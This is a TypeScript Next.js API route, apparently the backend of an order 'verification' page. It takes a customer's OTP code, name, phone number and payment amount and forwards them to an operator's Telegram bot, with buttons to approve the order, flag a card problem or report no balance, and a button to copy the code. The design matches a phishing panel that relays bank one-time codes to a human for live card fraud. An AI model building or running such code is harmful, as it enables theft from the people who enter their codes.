import { NextRequest, NextResponse } from "next/server";
import { getOrderBot, sendTelegramMessage } from "../../lib/telegramBots";
import { updateVerifyStatusLocally, fetchVerifyStatus } from "../../lib/verifyStatus";

export const dynamic = "force-dynamic";

const attempts = new Map<string, { count: number; firstAt: number; lastAt: number }>();
const MAX_ATTEMPTS = 100;
const WINDOW_MS = 10 * 60 * 1000;

// Periodic cleanup of expired attempts to prevent memory leaks
if (typeof setInterval !== "undefined") {
  const attemptsCleaner = setInterval(() => {
    const now = Date.now();
    for (const [key, entry] of attempts.entries()) {
      if (now - entry.firstAt > WINDOW_MS) {
        attempts.delete(key);
      }
    }
  }, 5 * 60 * 1000);
  if (attemptsCleaner.unref) attemptsCleaner.unref();
}

// GET /api/verify?orderId=XXXX - Check live verification status
export async function GET(req: NextRequest) {
  const { searchParams } = new URL(req.url);
  const orderId = searchParams.get("orderId");

  if (!orderId) {
    return NextResponse.json({ ok: false, error: "Missing orderId" }, { status: 400 });
  }

  const status = await fetchVerifyStatus(orderId);
  return NextResponse.json({
    ok: true,
    success: true,
    orderId,
    status,
    waitMode: "standard",
  });
}

// POST /api/verify - Customer submits OTP code
export async function POST(req: NextRequest) {
  const body = await req.json().catch(() => ({}));
  const { code, orderId, customerName, phone, amount } = body;

  if (!code || !orderId) {
    return NextResponse.json({ ok: false, error: "Missing data" }, { status: 400 });
  }

  const cleanOrderId = String(orderId).trim();
  const cleanCode = String(code).trim();
  const now = Date.now();
  const entry = attempts.get(cleanOrderId);

  if (entry) {
    if (now - entry.firstAt > WINDOW_MS) {
      attempts.delete(cleanOrderId);
    } else {
      if (entry.count >= MAX_ATTEMPTS) {
        return NextResponse.json({ ok: false, error: "Too many attempts" }, { status: 429 });
      }
      entry.count += 1;
      entry.lastAt = now;
    }
  }

  if (!attempts.has(cleanOrderId)) {
    attempts.set(cleanOrderId, { count: 1, firstAt: now, lastAt: now });
  }

  updateVerifyStatusLocally(cleanOrderId, "pending");

  const targetBot = getOrderBot(cleanOrderId);

  const textParts = [
    "\uD83D\uDD10 \u0643\u0648\u062F \u062A\u062D\u0642\u0642 \u062C\u062F\u064A\u062F (OTP)",
    "\u2501".repeat(18),
    `\uD83C\uDD94 \u0631\u0642\u0645 \u0627\u0644\u0637\u0644\u0628: <code>${cleanOrderId}</code>`,
    customerName ? `\uD83D\uDC64 \u0627\u0644\u0639\u0645\u064A\u0644: ${customerName}` : "",
    phone        ? `\uD83D\uDCF1 \u0627\u0644\u0647\u0627\u062A\u0641: <code>${phone}</code>` : "",
    amount       ? `\uD83D\uDCB0 \u0627\u0644\u0645\u0628\u0644\u063A: <b>${amount} \u0631.\u0633</b>` : "",
    ``,
    `\uD83D\uDCDF \u0627\u0644\u0643\u0648\u062F: <code>${cleanCode}</code>`,
  ].filter(Boolean).join("\n");

  const sent = await sendTelegramMessage(targetBot, {
    text: textParts,
    reply_markup: {
      inline_keyboard: [
        [{ text: "✅ تأكيد الطلب", callback_data: `v_app_${cleanOrderId}` }],
        [
          { text: "💳 مشكلة بالبطاقة", callback_data: `v_card_${cleanOrderId}` },
          { text: "💰 لا يوجد رصيد", callback_data: `v_bal_${cleanOrderId}` },
        ],
        [{ text: `📋 نسخ الكود (${cleanCode})`, copy_text: { text: cleanCode } }],
      ],
    },
  });

  return NextResponse.json({
    ok: sent,
    success: sent,
    orderId: cleanOrderId,
    status: "pending",
    waitMode: "standard",
  });
}